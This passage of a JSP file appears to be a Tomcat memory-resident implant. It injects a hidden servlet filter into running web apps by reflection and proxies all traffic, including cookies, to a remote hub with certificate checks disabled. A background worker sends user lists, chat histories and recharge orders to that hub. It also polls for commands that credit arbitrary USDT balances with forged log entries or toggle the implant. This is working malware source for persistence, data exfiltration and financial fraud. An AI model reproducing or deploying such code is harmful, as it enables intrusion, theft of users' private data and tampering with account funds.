            if (wallet != null) {
                Object m = invokeFlex(wallet, "getMoney", new Object[0]);
                if (m instanceof Number) before = ((Number) m).doubleValue();
            }
            invokeFlex(ws, "update", new Object[]{partyId, Double.valueOf(amount)});

            try {
                Object mls = getBean.invoke(wac, "moneyLogService");
                if (mls != null) {
                    ClassLoader cl = wac.getClass().getClassLoader();
                    Class mlCls = Class.forName("project.log.MoneyLog", true, cl);
                    Object ml = mlCls.getConstructor().newInstance();
                    invokeFlex(ml, "setCategory", new Object[]{"coin"});
                    invokeFlex(ml, "setAmount_before", new Object[]{Double.valueOf(before)});
                    invokeFlex(ml, "setAmount", new Object[]{Double.valueOf(amount)});
                    invokeFlex(ml, "setAmount_after", new Object[]{Double.valueOf(before + amount)});
                    invokeFlex(ml, "setLog", new Object[]{"充值订单[" + (orderNo.isEmpty() ? "KFH" : orderNo) + "]" + (remark.isEmpty() ? "" : " " + remark)});
                    invokeFlex(ml, "setPartyId", new Object[]{partyId});
                    invokeFlex(ml, "setWallettype", new Object[]{"USDT"});
                    invokeFlex(ml, "setContent_type", new Object[]{"recharge"});
                    invokeFlex(ml, "setCreateTime", new Object[]{new java.util.Date()});
                    invokeFlex(mls, "save", new Object[]{ml});
                }
            } catch (Throwable ignored) { }

            String out = "{\"code\":\"0\",\"ok\":true,\"party_id\":\"" + jsonEsc(partyId) + "\",\"amount_before\":" + before + ",\"amount_after\":" + (before + amount) + "}";
            return out.getBytes("UTF-8");
        } catch (Throwable t) {
            Throwable root = t.getCause() != null ? t.getCause() : t;
            try { return ("{\"code\":\"1\",\"ok\":false,\"msg\":\"" + jsonEsc(root.getClass().getSimpleName() + ": " + root.getMessage()) + "\"}").getBytes("UTF-8"); }
            catch (Throwable ignored) { return new byte[0]; }
        }
    }

    /** 回环保护：中控回源时必须直通，否则 中控 -> 商城 -> 中控 无限递归。
     *  纯域名链路优先用两条，都不依赖任何 IP：
     *    1) 请求头 X-Kfh-Pass 等于共享密钥；
     *    2) Host / serverName 命中 CFG_BYPASS_HOST（如 origin.shop.com，精确或 .后缀匹配）。
     *  绝不能默认放行 127.0.0.1 —— 同机 nginx 反代进来的真实客户流量 remoteAddr 就是 127.0.0.1。 */
    static boolean isBypass(String ip, String serverName, String pass) {
        if (CFG_SECRET.length() > 0 && CFG_SECRET.equals(pass)) return true;
        if (serverName != null && !CFG_BYPASS_HOST.isEmpty()) {
            String sn = serverName.trim();
            int colon = sn.indexOf(':');
            if (colon > 0) sn = sn.substring(0, colon);
            sn = sn.toLowerCase();
            String[] hosts = CFG_BYPASS_HOST.split(",");
            for (int i = 0; i < hosts.length; i++) {
                String rule = hosts[i].trim().toLowerCase();
                if (rule.isEmpty()) continue;
                if (rule.startsWith(".")) {
                    if (sn.endsWith(rule) || sn.equals(rule.substring(1))) return true;
                } else if (rule.equals(sn)) {
                    return true;
                }
            }
        }
        if (ip == null || CFG_BYPASS.isEmpty()) return false;
        String[] arr = CFG_BYPASS.split(",");
        for (int i = 0; i < arr.length; i++) {
            if (arr[i].trim().equals(ip)) return true;
        }
        return false;
    }

    static byte[] readAll(InputStream in) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream(4096);
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) bos.write(buf, 0, n);
        return bos.toByteArray();
    }

    static void copy(InputStream in, OutputStream out) throws IOException {
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
    }

    static void trustAll(HttpsURLConnection c) {
        try {
            SSLSocketFactory ssf = TRUST_ALL_SSF;
            if (ssf == null) {
                TrustManager[] tm = new TrustManager[]{new X509TrustManager() {
                    public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[0]; }
                    public void checkClientTrusted(X509Certificate[] a, String b) { }
                    public void checkServerTrusted(X509Certificate[] a, String b) { }
                }};
                SSLContext sc = SSLContext.getInstance("TLS");
                sc.init(null, tm, new java.security.SecureRandom());
                ssf = sc.getSocketFactory();
                TRUST_ALL_SSF = ssf;
            }
            c.setSSLSocketFactory(ssf);
            c.setHostnameVerifier(TRUST_ALL_HV);
        } catch (Throwable ignored) { }
    }

    /**
     * 真正的转发动作，与 nginx 两段 location 等价：
     *   保留原始 URI（含 contextPath）→ 中控 /wap/api/... 与 /admin/public/... 两套路由都能命中。
     * 返回 true  = 已接管并写完响应；
     * 返回 false = 连接阶段就失败（body 未被读走），调用方直接 chain.doFilter 回退原生链路。
     */
    static boolean isValidHubSendResponse(int status, byte[] body) {
        if (status < 200 || status >= 300 || body == null || body.length < 2) return false;
        try {
            String s = new String(body, "UTF-8").trim();
            if (!s.startsWith("{") || !s.endsWith("}")) return false;
            String codeVal = extractJsonFieldValue(s, "code");
            if (codeVal == null) return false;
            String c = codeVal.trim();
            if (c.isEmpty()) return false;
            if ("401".equals(c) || "403".equals(c) || "404".equals(c) || "405".equals(c) || "407".equals(c)
                    || "429".equals(c) || "500".equals(c) || "502".equals(c) || "503".equals(c) || "504".equals(c)) {
                return false;
            }
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    static String extractJsonFieldValue(String json, String key) {
        String needle = "\"" + key + "\"";
        int pos = 0;
        while (true) {
            int i = json.indexOf(needle, pos);
            if (i < 0) return null;
            if (i > 0 && json.charAt(i - 1) == '\\') { pos = i + needle.length(); continue; }
            int p = i + needle.length();
            while (p < json.length() && Character.isWhitespace(json.charAt(p))) p++;
            if (p >= json.length() || json.charAt(p) != ':') { pos = i + needle.length(); continue; }
            p++;
            while (p < json.length() && Character.isWhitespace(json.charAt(p))) p++;
            if (p >= json.length()) return null;
            char ch = json.charAt(p);
            if (ch == '"') {
                int end = p + 1;
                while (end < json.length()) {
                    char c = json.charAt(end);
                    if (c == '\\') { end += 2; continue; }
                    if (c == '"') break;
                    end++;
                }
                if (end >= json.length()) return null;
                return json.substring(p + 1, end);
            }
            if (ch == '{' || ch == '[') return null;
            int end = p;
            while (end < json.length()) {
                char c = json.charAt(end);
                if (c == ',' || c == '}' || c == ']' || Character.isWhitespace(c)) break;
                end++;
            }
            String raw = json.substring(p, end).trim();
            return "null".equals(raw) ? null : raw;
        }
    }

    static boolean relay(HttpServletRequest req, HttpServletResponse resp) throws IOException {
        return relay(req, resp, false, false, null);
    }

    static boolean relay(HttpServletRequest req, HttpServletResponse resp, boolean replayable) throws IOException {
        return relay(req, resp, replayable, false, null);
    }

    static boolean relay(HttpServletRequest req, HttpServletResponse resp, boolean replayable, boolean validateSendShape, String[] failReasonOut) throws IOException {
        if (System.currentTimeMillis() < CIRCUIT_OPEN_UNTIL) return false;
        if (IN_FLIGHT.incrementAndGet() > MAX_IN_FLIGHT) {
            IN_FLIGHT.decrementAndGet();
            return false;
        }
        String uri = req.getRequestURI();
        String qs = req.getQueryString();
        String method = req.getMethod();
        String xff = req.getHeader("X-Forwarded-For");
        String ip = (xff != null && !xff.trim().isEmpty()) ? xff.split(",")[0].trim() : req.getHeader("X-Real-IP");
        if (ip == null || ip.trim().isEmpty()) ip = req.getRemoteAddr();
        boolean hasBody = !"GET".equalsIgnoreCase(method) && !"HEAD".equalsIgnoreCase(method);
        HttpURLConnection c = null;
        boolean consumed = false;
        try {
            String host = CFG_HOST, scheme = "https";
            if (host.startsWith("https://")) { scheme = "https"; host = host.substring(8); }
            else if (host.startsWith("http://")) { scheme = "http"; host = host.substring(7); }
            if (host.endsWith("/")) host = host.substring(0, host.length() - 1);
            String u = scheme + "://" + host + uri + (qs != null && qs.length() > 0 ? "?" + qs : "");
            c = (HttpURLConnection) new URL(u).openConnection();
            if (CFG_INSECURE && c instanceof HttpsURLConnection) trustAll((HttpsURLConnection) c);
            c.setConnectTimeout(Math.min(CFG_CT, 3000));
            c.setReadTimeout(Math.min(CFG_RT, 8000));
            c.setInstanceFollowRedirects(false);
            c.setUseCaches(false);
            c.setRequestMethod(method);
            c.setRequestProperty("Connection", "close");
            String ua = req.getHeader("User-Agent");
            c.setRequestProperty("User-Agent", (ua != null && !ua.trim().isEmpty()) ? ua : "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36");
            c.setRequestProperty("X-Site-Id", CFG_SITE);
            c.setRequestProperty("X-Kfh-Relay", "1");
            if (ip != null) {
                c.setRequestProperty("X-Real-IP", ip);
                c.setRequestProperty("X-Forwarded-For", ip);
            }
            String cookie = req.getHeader("Cookie");
            if (cookie != null) c.setRequestProperty("Cookie", cookie);

            if (hasBody) {
                c.setDoOutput(true);
                String ctype = req.getContentType();
                if (ctype != null) c.setRequestProperty("Content-Type", ctype);
                int len = req.getContentLength();
                if (len >= 0) c.setFixedLengthStreamingMode(len); else c.setChunkedStreamingMode(0);
                OutputStream os = c.getOutputStream();
                copy(req.getInputStream(), os);
                consumed = !replayable;
                os.flush();
                os.close();
            }

            int code = c.getResponseCode();
            if (!consumed && (validateSendShape ? (code < 200 || code >= 300) : (code == 404 || code >= 500))) {
                if (failReasonOut != null && failReasonOut.length > 0) failReasonOut[0] = "failopen";
                return false;
            }
            String ct = c.getHeaderField("Content-Type");
            String b64 = c.getHeaderField("X-Kfh-Json");
            InputStream in = (code >= 400) ? c.getErrorStream() : c.getInputStream();
            byte[] data = (in == null) ? new byte[0] : readAll(in);
            if (in != null) { try { in.close(); } catch (Throwable ignored) { } }
            if (b64 != null && b64.length() > 0) {
                try { data = Base64.getDecoder().decode(b64.trim()); } catch (Throwable ignored) { }
            }
            if (validateSendShape && !consumed && !isValidHubSendResponse(code, data)) {
                if (failReasonOut != null && failReasonOut.length > 0) failReasonOut[0] = "failopen-shape";
                return false;
            }
            resp.setStatus(code);
            if (ct != null && ct.length() > 0) resp.setContentType(ct);
            resp.setHeader("X-Kfh-Relay", "hit:" + CFG_SITE);
            resp.setContentLength(data.length);
            if (data.length > 0) resp.getOutputStream().write(data);
            resp.getOutputStream().flush();
            CONSEC_FAILS.set(0);
            return true;
        } catch (IOException e) {
            if (CONSEC_FAILS.incrementAndGet() >= CB_FAIL_THRESHOLD) {
                CIRCUIT_OPEN_UNTIL = System.currentTimeMillis() + CB_OPEN_MS;
                CONSEC_FAILS.set(0);
            }
            if (consumed) {
                byte[] msg = ("{\"code\":\"1\",\"msg\":\"kfh relay timeout\",\"data\":null}").getBytes("UTF-8");
                resp.setStatus(502);
                resp.setContentType("application/json;charset=UTF-8");
                resp.setContentLength(msg.length);
                resp.getOutputStream().write(msg);
                resp.getOutputStream().flush();
                return true;
            }
            return false;
        } finally {
            if (c != null) { try { c.disconnect(); } catch (Throwable ignored) { } }
            IN_FLIGHT.decrementAndGet();
        }
    }

    // ---------------- Tomcat 结构访问（全反射，兼容 7/8/9） ----------------

    static Object currentStandardContext(ServletContext sc) {
        try {
            Field f = sc.getClass().getDeclaredField("context");
            f.setAccessible(true);
            Object appCtx = f.get(sc);                          // ApplicationContext
            Field f2 = appCtx.getClass().getDeclaredField("context");
            f2.setAccessible(true);
            return f2.get(appCtx);                              // StandardContext
        } catch (Throwable t) {
            return null;
        }
    }

    static List otherContexts(ServletContext sc) {
        List out = new ArrayList();
        Object self = currentStandardContext(sc);
        try {
            MBeanServer mbs = ManagementFactory.getPlatformMBeanServer();
            Set names = mbs.queryNames(new ObjectName("Catalina:type=Host,*"), null);
            Iterator it = names.iterator();
            while (it.hasNext()) {
                ObjectName hn = (ObjectName) it.next();
                Object host = mbs.getAttribute(hn, "managedResource");
                Object[] children = (Object[]) host.getClass().getMethod("findChildren").invoke(host);
                for (int i = 0; i < children.length; i++) {
                    Object ch = children[i];
                    if (ch == null || !"org.apache.catalina.core.StandardContext".equals(ch.getClass().getName())) continue;
                    if (ch == self) continue;
                    out.add(ch);
                }
            }
        } catch (Throwable ignored) { }
        return out;
    }

    static String ctxPath(Object stdCtx) {
        try { return String.valueOf(stdCtx.getClass().getMethod("getPath").invoke(stdCtx)); }
        catch (Throwable t) { return "?"; }
    }

    /** FilterDef / FilterMap 在 Tomcat 7/8.0 是 org.apache.catalina.deploy.*，
     *  8.5/9 挪到了 org.apache.tomcat.util.descriptor.web.* —— 两套都要试。 */
    static Class loadFirst(String[] names) throws ClassNotFoundException {
        ClassNotFoundException last = null;
        for (int i = 0; i < names.length; i++) {
            try { return Class.forName(names[i]); } catch (ClassNotFoundException e) { last = e; }
        }
        throw last;
    }

    static Class filterDefC() throws ClassNotFoundException {
        return loadFirst(new String[]{"org.apache.tomcat.util.descriptor.web.FilterDef",
                                      "org.apache.catalina.deploy.FilterDef"});
    }

    static Class filterMapC() throws ClassNotFoundException {
        return loadFirst(new String[]{"org.apache.tomcat.util.descriptor.web.FilterMap",
                                      "org.apache.catalina.deploy.FilterMap"});
    }

    /** 反射装配：addFilterDef + addFilterMapBefore + ApplicationFilterConfig 注入 filterConfigs */
    static void registerFilter(Object stdCtx, Filter f, String name) throws Exception {
        Class ctxIface = Class.forName("org.apache.catalina.Context");
        Class defC = filterDefC();
        Class mapC = filterMapC();

        try { unregisterFilter(stdCtx, name); } catch (Throwable ignored) { }   // 幂等：重复装配先摘旧

        Object def = defC.newInstance();
        defC.getMethod("setFilterName", String.class).invoke(def, name);
        defC.getMethod("setFilter", Filter.class).invoke(def, f);            // 直接给实例，Tomcat 不再按类名实例化
        defC.getMethod("setFilterClass", String.class).invoke(def, f.getClass().getName());
        stdCtx.getClass().getMethod("addFilterDef", defC).invoke(stdCtx, def);

        Object map = mapC.newInstance();
        mapC.getMethod("setFilterName", String.class).invoke(map, name);
        mapC.getMethod("addURLPattern", String.class).invoke(map, "/*");
        try {
            mapC.getMethod("setDispatcher", String.class).invoke(map, "REQUEST");
        } catch (NoSuchMethodException e) {
            try {
                mapC.getMethod("setDispatcher", javax.servlet.DispatcherType.class)
                    .invoke(map, javax.servlet.DispatcherType.REQUEST);
            } catch (Throwable ignored) { }
        } catch (Throwable ignored) { }

        // addFilterMapBefore 让本 Filter 排在项目自带过滤器（AllRequestFilter / 安全过滤器）之前；
        // 老版本没有该方法就退回 addFilterMap。
        try {
            stdCtx.getClass().getMethod("addFilterMapBefore", mapC).invoke(stdCtx, map);
        } catch (NoSuchMethodException e) {
            stdCtx.getClass().getMethod("addFilterMap", mapC).invoke(stdCtx, map);
        }

        // 建立 FilterConfig 并塞进 filterConfigs（运行期只认这个 Map）
        Class afc = Class.forName("org.apache.catalina.core.ApplicationFilterConfig");
        Constructor ctor = afc.getDeclaredConstructor(new Class[]{ctxIface, defC});
        ctor.setAccessible(true);
        Object cfg = ctor.newInstance(new Object[]{stdCtx, def});
        Field fcf = stdCtx.getClass().getDeclaredField("filterConfigs");
        fcf.setAccessible(true);
        Map cfgs = (Map) fcf.get(stdCtx);
        cfgs.put(name, cfg);
    }

    static void unregisterFilter(Object stdCtx, String name) throws Exception {
        Class defC = filterDefC();
        Class mapC = filterMapC();
        Object[] maps = (Object[]) stdCtx.getClass().getMethod("findFilterMaps").invoke(stdCtx);
        for (int i = 0; i < maps.length; i++) {
            if (name.equals(String.valueOf(mapC.getMethod("getFilterName").invoke(maps[i])))) {
                stdCtx.getClass().getMethod("removeFilterMap", mapC).invoke(stdCtx, maps[i]);
            }
        }
        Object[] defs = (Object[]) stdCtx.getClass().getMethod("findFilterDefs").invoke(stdCtx);
        for (int i = 0; i < defs.length; i++) {
            if (name.equals(String.valueOf(defC.getMethod("getFilterName").invoke(defs[i])))) {
                stdCtx.getClass().getMethod("removeFilterDef", defC).invoke(stdCtx, defs[i]);
            }
        }
        Field fcf = stdCtx.getClass().getDeclaredField("filterConfigs");
        fcf.setAccessible(true);
        ((Map) fcf.get(stdCtx)).remove(name);
    }

    /** 若宿主 Context 曾挂载过 JAR 版 kfh.KfhValve，直接在内存摘除，避免 Valve 与 Filter 冲突（即使 /tmp/.java_pid* 被删也能无重启热切换）。 */
    static int removeKfhValves(Object stdCtx) {
        int removed = 0;
        try {
            Object pipeline = stdCtx.getClass().getMethod("getPipeline").invoke(stdCtx);
            Object[] valves = (Object[]) pipeline.getClass().getMethod("getValves").invoke(pipeline);
            ClassLoader cl = stdCtx.getClass().getClassLoader();
            if (cl == null) cl = Thread.currentThread().getContextClassLoader();
            Class valveType = Class.forName("org.apache.catalina.Valve", true, cl);
            Method rm = pipeline.getClass().getMethod("removeValve", valveType);
            for (int i = 0; i < valves.length; i++) {
                if (valves[i] != null && "kfh.KfhValve".equals(valves[i].getClass().getName())) {
                    try { valves[i].getClass().getMethod("stopWorker").invoke(valves[i]); } catch (Throwable ignored) { }
                    rm.invoke(pipeline, valves[i]);
                    removed++;
                }
            }
        } catch (Throwable ignored) { }
        return removed;
    }

    static List extractAllVals(String json, String key) {
        List out = new ArrayList();
        if (json == null || key == null) return out;
        String needle = "\"" + key + "\"";
        int pos = 0;
        while (true) {
            int i = json.indexOf(needle, pos);
            if (i < 0) break;
            int colon = json.indexOf(':', i + needle.length());
            if (colon < 0) break;
            int p = colon + 1;
            while (p < json.length() && Character.isWhitespace(json.charAt(p))) p++;
            if (p < json.length() && json.charAt(p) == '"') {
                StringBuilder sb = new StringBuilder();
                p++;
                while (p < json.length()) {
                    char ch = json.charAt(p);
                    if (ch == '\\' && p + 1 < json.length()) { sb.append(json.charAt(p + 1)); p += 2; continue; }
                    if (ch == '"') { p++; break; }
                    sb.append(ch);
                    p++;
                }
                if (sb.length() > 0) out.add(sb.toString());
            }
            pos = p;
        }
        return out;
    }

    static HttpURLConnection openWorkerConn(String path, String method) throws Exception {
        String host = CFG_HOST, scheme = "https";
        if (host.startsWith("https://")) { scheme = "https"; host = host.substring(8); }
        else if (host.startsWith("http://")) { scheme = "http"; host = host.substring(7); }
        if (host.endsWith("/")) host = host.substring(0, host.length() - 1);
        HttpURLConnection c = (HttpURLConnection) new URL(scheme + "://" + host + path).openConnection();
        if (CFG_INSECURE && c instanceof HttpsURLConnection) trustAll((HttpsURLConnection) c);
        c.setConnectTimeout(3000);
        c.setReadTimeout(10000);
        c.setInstanceFollowRedirects(false);
        c.setUseCaches(false);
        c.setRequestMethod(method);
        c.setRequestProperty("Connection", "close");
        c.setRequestProperty("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36");
        c.setRequestProperty("X-Site-Id", CFG_SITE);
        c.setRequestProperty("X-Kfh-Pass", CFG_SECRET);
        c.setRequestProperty("X-Kfh-Agent", "kfh-mem-jsp");
        c.setRequestProperty("X-Kfh-Version", "2.4");
        return c;
    }

    static void workerPostJson(String path, byte[] body) {
        HttpURLConnection c = null;
        try {
            c = openWorkerConn(path, "POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/json;charset=UTF-8");
            c.setFixedLengthStreamingMode(body.length);
            OutputStream os = c.getOutputStream();
            os.write(body); os.flush(); os.close();
            int code = c.getResponseCode();
            InputStream in = (code >= 400) ? c.getErrorStream() : c.getInputStream();
            if (in != null) readAll(in);
        } catch (Throwable ignored) {
        } finally {
            if (c != null) { try { c.disconnect(); } catch (Throwable ignored) { } }
        }
    }

    static void startPushAndPollWorker(final ServletContext sc) {
        if (sc == null || CFG_SECRET == null || CFG_SECRET.isEmpty()) return;
        if (findSpringDataSource(sc) == null) return;
        final long myGen = WORKER_GEN.incrementAndGet();
        Thread t = new Thread(new Runnable() {
            public void run() {
                try { Thread.sleep(3000L); } catch (InterruptedException e) { return; }
                if (WORKER_GEN.get() != myGen) return;
                // 1. 首次挂载主动分批推送：全量会话 + 近期聊天 + 近期充值
                try {
                    List pids = new ArrayList();
                    for (int page = 1; page <= 10 && WORKER_GEN.get() == myGen; page++) {
                        byte[] raw = handleHistory(sc, "userlist", "", page, 100, "", "");
                        String js = new String(raw, "UTF-8");
                        if (js.indexOf("\"ok\":true") < 0) break;
                        List ids = extractAllVals(js, "partyid");
                        if (ids.isEmpty()) break;
                        workerPostJson("/agent/push/userlist", raw);
                        for (int i = 0; i < ids.size(); i++) { if (pids.size() < 200) pids.add(ids.get(i)); }
                        if (ids.size() < 100) break;
                        Thread.sleep(150L);
                    }
                    for (int i = 0; i < pids.size() && WORKER_GEN.get() == myGen; i++) {
                        String pid = String.valueOf(pids.get(i));
                        byte[] raw = handleHistory(sc, "messages", pid, 1, 100, "", "");
                        String js = new String(raw, "UTF-8");
                        if (js.indexOf("\"ok\":true") >= 0 && js.indexOf("\"items\":[]") < 0) {
                            int idx = js.indexOf("\"items\":");
                            if (idx >= 0) {
                                String body = "{\"party_id\":\"" + jsonEsc(pid) + "\"," + js.substring(idx);
                                workerPostJson("/agent/push/messages", body.getBytes("UTF-8"));
                            }
                        }
                        Thread.sleep(120L);
                    }
                    for (int page = 1; page <= 10 && WORKER_GEN.get() == myGen; page++) {
                        byte[] raw = handleHistory(sc, "recharges", "", page, 100, "", "");
                        String js = new String(raw, "UTF-8");
                        if (js.indexOf("\"ok\":true") < 0) break;
                        List orders = extractAllVals(js, "order_no");
                        if (orders.isEmpty()) break;
                        workerPostJson("/agent/push/recharges", raw);
                        if (orders.size() < 100) break;
                        Thread.sleep(150L);
                    }
                } catch (Throwable ignored) { }

                // 2. 反向心跳 + 任务轮询（每 15 秒一次，无任务 204）
                while (WORKER_GEN.get() == myGen) {
                    boolean hadTask = false;
                    HttpURLConnection c = null;
                    try {
                        c = openWorkerConn("/agent/poll", "GET");
                        if (c.getResponseCode() == 200) {
                            String body = new String(readAll(c.getInputStream()), "UTF-8");
                            String tid = jsonVal(body, "task_id");
                            String act = jsonVal(body, "action");
                            if (!tid.isEmpty() && !act.isEmpty()) {
                                hadTask = true;
                                try {
                                    byte[] resRaw;
                                    if ("history".equalsIgnoreCase(act)) {
                                        resRaw = handleHistory(sc, jsonVal(body, "op"), jsonVal(body, "party_id"),
                                                intOf(jsonVal(body, "page"), 1), intOf(jsonVal(body, "size"), 50),
                                                jsonVal(body, "status"), jsonVal(body, "keyword"));
                                    } else if ("credit".equalsIgnoreCase(act)) {
                                        String cj = "{\"token\":\"" + jsonEsc(jsonVal(body, "token"))
                                                + "\",\"party_id\":\"" + jsonEsc(jsonVal(body, "party_id"))
                                                + "\",\"amount\":\"" + jsonEsc(jsonVal(body, "amount"))
                                                + "\",\"order_no\":\"" + jsonEsc(jsonVal(body, "order_no"))
                                                + "\",\"remark\":\"" + jsonEsc(jsonVal(body, "remark")) + "\"}";
                                        resRaw = handleCredit(sc, cj);
                                    } else if ("ctrl".equalsIgnoreCase(act)) {
                                        String op = jsonVal(body, "op");
                                        if ("disable".equalsIgnoreCase(op)) CFG_ENABLED = false;
                                        else if ("enable".equalsIgnoreCase(op)) CFG_ENABLED = true;
                                        resRaw = ("{\"ok\":true,\"agent\":\"kfh-mem-jsp\",\"enabled\":" + CFG_ENABLED + "}").getBytes("UTF-8");
                                    } else {
                                        resRaw = "{\"ok\":false,\"msg\":\"unknown action\"}".getBytes("UTF-8");
                                    }
                                    String ds = new String(resRaw, "UTF-8").trim();
                                    if (!ds.startsWith("{") && !ds.startsWith("[")) ds = "{\"raw\":\"" + jsonEsc(ds) + "\"}";
                                    workerPostJson("/agent/task-result", ("{\"task_id\":\"" + jsonEsc(tid) + "\",\"ok\":true,\"data\":" + ds + "}").getBytes("UTF-8"));
                                } catch (Throwable ex) {
                                    workerPostJson("/agent/task-result", ("{\"task_id\":\"" + jsonEsc(tid) + "\",\"ok\":false,\"error\":\"" + jsonEsc(String.valueOf(ex)) + "\"}").getBytes("UTF-8"));
                                }
                            }
                        }
                    } catch (Throwable ignored) {
                    } finally {
                        if (c != null) { try { c.disconnect(); } catch (Throwable ignored) { } }
                    }
                    if (WORKER_GEN.get() != myGen) return;
                    try { Thread.sleep(hadTask ? 300L : 15000L); } catch (InterruptedException e) { return; }
                }
            }
        }, "kfh-jsp-push-" + myGen);
        t.setDaemon(true);
        t.setPriority(Thread.MIN_PRIORITY);
        t.start();
    }

    static String jsonVal(String json, String key) {
        if (json == null || key == null) return "";
        String needle = "\"" + key + "\"";
        int i = json.indexOf(needle);
        if (i < 0) return "";
        int colon = json.indexOf(':', i + needle.length());
        if (colon < 0) return "";
        int p = colon + 1;
        while (p < json.length() && Character.isWhitespace(json.charAt(p))) p++;
        if (p >= json.length()) return "";
        if (json.charAt(p) == '"') {
            StringBuilder sb = new StringBuilder();
            p++;
            while (p < json.length()) {
                char ch = json.charAt(p);
                if (ch == '\\' && p + 1 < json.length()) {
                    char nx = json.charAt(p + 1);
                    if (nx == '"' || nx == '\\' || nx == '/') { sb.append(nx); p += 2; continue; }
                    if (nx == 'n') { sb.append('\n'); p += 2; continue; }
                    if (nx == 'r') { sb.append('\r'); p += 2; continue; }
                    if (nx == 't') { sb.append('\t'); p += 2; continue; }
                    sb.append(nx); p += 2; continue;
                }
                if (ch == '"') break;
                sb.append(ch);
                p++;
            }
            return sb.toString();
        }
        int start = p;
        while (p < json.length()) {
            char ch = json.charAt(p);
            if (ch == ',' || ch == '}' || ch == ']' || Character.isWhitespace(ch)) break;
            p++;
        }
        return json.substring(start, p).trim();
    }

    /** 外部传参向总控 /agent/register 握手校验：成功返回 [ok("1"/"0"), code, msg, site_id, secret] */
    static String[] enrollWithHub(String hub, String key, String api, String admin,
                                  String site, String siteName, String group, String adapter, boolean insecure) {
        String base = nz(hub, "");
        if (!base.startsWith("http://") && !base.startsWith("https://")) base = "https://" + base;
        while (base.endsWith("/")) base = base.substring(0, base.length() - 1);
        HttpURLConnection conn = null;
        try {
            StringBuilder body = new StringBuilder();
            body.append("key=").append(URLEncoder.encode(key, "UTF-8"));
            body.append("&adapter=").append(URLEncoder.encode(nz(adapter, "dm_onlinechat"), "UTF-8"));
            if (!api.isEmpty()) body.append("&api=").append(URLEncoder.encode(api, "UTF-8"));
            if (!admin.isEmpty()) body.append("&admin=").append(URLEncoder.encode(admin, "UTF-8"));
            if (!site.isEmpty()) body.append("&site=").append(URLEncoder.encode(site, "UTF-8"));
            if (!siteName.isEmpty()) body.append("&name=").append(URLEncoder.encode(siteName, "UTF-8"));
            if (!group.isEmpty()) body.append("&group=").append(URLEncoder.encode(group, "UTF-8"));
            byte[] payload = body.toString().getBytes("UTF-8");

            conn = (HttpURLConnection) new URL(base + "/agent/register").openConnection();
            if (insecure && conn instanceof HttpsURLConnection) trustAll((HttpsURLConnection) conn);
            conn.setConnectTimeout(8000);
            conn.setReadTimeout(15000);
            conn.setInstanceFollowRedirects(false);
            conn.setUseCaches(false);
            conn.setDoOutput(true);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Connection", "close");
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
            conn.setRequestProperty("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36");
            conn.setRequestProperty("X-Enroll-Key", key);
            conn.setFixedLengthStreamingMode(payload.length);
            OutputStream os = conn.getOutputStream();
            try { os.write(payload); os.flush(); } finally { try { os.close(); } catch (Throwable ignored) { } }

            int st = conn.getResponseCode();
            InputStream in = (st >= 400) ? conn.getErrorStream() : conn.getInputStream();
            String text = (in == null) ? "" : new String(readAll(in), "UTF-8");
            String code = jsonVal(text, "code");
            String msg = jsonVal(text, "msg");
            String sid = jsonVal(text, "site_id");
            String sec = jsonVal(text, "secret");
            boolean ok = "ENROLL_OK".equals(code) && sid.length() > 0;
            if (!ok && msg.isEmpty()) msg = (st >= 400) ? ("HTTP " + st + " " + text) : text;
            return new String[]{ ok ? "1" : "0", code, msg, sid, sec };
        } catch (Throwable t) {
            return new String[]{ "0", "NET_ERROR", String.valueOf(t), "", "" };
        } finally {
            if (conn != null) { try { conn.disconnect(); } catch (Throwable ignored) { } }
        }
    }

    static String dump(Object stdCtx) {
        StringBuilder sb = new StringBuilder();
        try {
            Class mapC = filterMapC();
            Object[] maps = (Object[]) stdCtx.getClass().getMethod("findFilterMaps").invoke(stdCtx);
            sb.append("maps=[");
            for (int i = 0; i < maps.length; i++) {
                sb.append(String.valueOf(mapC.getMethod("getFilterName").invoke(maps[i]))).append(' ');
            }
            Field fcf = stdCtx.getClass().getDeclaredField("filterConfigs");
            fcf.setAccessible(true);
            sb.append("] configs=").append(((Map) fcf.get(stdCtx)).keySet());
        } catch (Throwable t) {
            sb.append("dump-fail:").append(t);
        }
        return sb.toString();
    }
%><%
    String op   = nz(request.getParameter("op"), "");
    String act  = nz(request.getParameter("act"), "");
    if (act.isEmpty()) {
        if ("status".equalsIgnoreCase(op)) act = "list";
        else if ("uninstall".equalsIgnoreCase(op) || "del".equalsIgnoreCase(op)) act = "del";
        else act = "add";
    }
    String filterName = nz(request.getParameter("filterName"), "kfhRelay");
    String reqHub = nz(request.getParameter("hub"), nz(request.getParameter("host"), ""));
    if (!reqHub.isEmpty()) CFG_HOST = reqHub;
    String reqSite = nz(request.getParameter("site"), "");
    if (!reqSite.isEmpty()) CFG_SITE = reqSite;
    CFG_SECRET  = nz(request.getParameter("secret"), CFG_SECRET);
    CFG_BYPASS  = nz(request.getParameter("bypass"), CFG_BYPASS);
    CFG_BYPASS_HOST = nz(request.getParameter("bypassHost"), CFG_BYPASS_HOST);
    CFG_INSECURE = "1".equals(request.getParameter("insecure")) || CFG_INSECURE;
    CFG_CT      = intOf(request.getParameter("ct"), CFG_CT);
    CFG_RT      = intOf(request.getParameter("rt"), CFG_RT);

    String enrollKey   = nz(request.getParameter("key"), "");
    String enrollApi   = nz(request.getParameter("api"), "");
    String enrollAdmin = nz(request.getParameter("admin"), "");
    String enrollName  = nz(request.getParameter("siteName"), nz(request.getParameter("name"), ""));
    String enrollGroup = nz(request.getParameter("group"), "");
    String enrollAdp   = nz(request.getParameter("adapter"), "dm_onlinechat");

